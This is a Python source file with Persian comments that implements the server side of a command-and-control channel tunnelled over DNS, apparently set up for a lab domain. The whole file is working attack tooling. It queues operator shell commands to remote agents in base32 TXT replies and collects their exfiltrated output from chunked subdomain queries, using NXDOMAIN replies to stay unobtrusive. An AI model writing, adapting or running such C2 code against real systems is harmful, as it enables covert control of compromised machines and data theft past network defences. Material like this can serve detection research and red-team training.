# ---------- server.py ----------
import base64, socketserver, threading, sys, time
from dnslib import DNSRecord, QTYPE, RR, TXT, RCODE, DNSHeader

C2_DOMAIN = "c2lab.local."        # دامنه‌ای که NS آن دست شماست
LISTEN_IP = "0.0.0.0"
LISTEN_PORT = 5376

# دستور فعلی که باید به عامل برود
current_cmd = ""
# خروجی‌هایی که عامل تکه‌تکه می‌فرستد
buffers = {}          # {agent_id: [chunk0, chunk1, ...] }

def console():
    global current_cmd
    while True:
        cmd = input("CMD> ").strip()
        if cmd:
            current_cmd = base64.b32encode(cmd.encode()).decode()
            print(f"[+] Command queued for agents ({len(current_cmd)} base32 chars)")

class DNSHandler(socketserver.BaseRequestHandler):
    def handle(self):
        global current_cmd
        data, sock = self.request
        req = DNSRecord.parse(data)
        qname = str(req.q.qname)
        qtype = QTYPE[req.q.qtype]

        reply = DNSRecord(DNSHeader(id=req.header.id, qr=1, aa=1, ra=0), q=req.q)

        # ------------ مسیر دریافت خروجی ------------
        if qname.endswith(".out." + C2_DOMAIN):
            # <chunk>.<agent>.out.c2lab.local.
            labels = qname.split(".")
            chunk   = labels[0]
            agentid = labels[1]
            if chunk == "done":
                blob = "".join(buffers.get(agentid, []))
                try:
                    sys.stdout.write(f"\n[<] OUTPUT from {agentid}\n")
                    sys.stdout.write(base64.b32decode(blob).decode(errors="ignore") + "\n")
                except Exception as e:
                    print("[-] decode error:", e)
                buffers.pop(agentid, None)
            else:
                buffers.setdefault(agentid, []).append(chunk)
            # پاسخ NXDOMAIN (rcode 3)
            reply.header.rcode = RCODE.NXDOMAIN

        # ------------ مسیر ارسال فرمان ------------
        elif qname.endswith(".cmd." + C2_DOMAIN):
            agentid = qname.split(".")[0]
            if current_cmd:
                rr = RR(rname=req.q.qname, rtype=QTYPE.TXT, rclass=1,
                        ttl=30, rdata=TXT(current_cmd))
                reply.add_answer(rr)
                print(f"[>] Sent command to {agentid}")
                current_cmd = ""           # یکبار مصرف
            else:
                # بدون فرمان: NXDOMAIN برمی‌گردانیم
                reply.header.rcode = RCODE.NXDOMAIN
        else:
            # درخواست‌های دیگر را رد می‌کنیم
            reply.header.rcode = RCODE.NXDOMAIN

        sock.sendto(reply.pack(), self.client_address)

if __name__ == "__main__":
    threading.Thread(target=console, daemon=True).start()
    with socketserver.UDPServer((LISTEN_IP, LISTEN_PORT), DNSHandler) as srv:
        print(f"[*] DNS C2 listening on {LISTEN_IP}:{LISTEN_PORT} for {C2_DOMAIN}")
        srv.serve_forever()
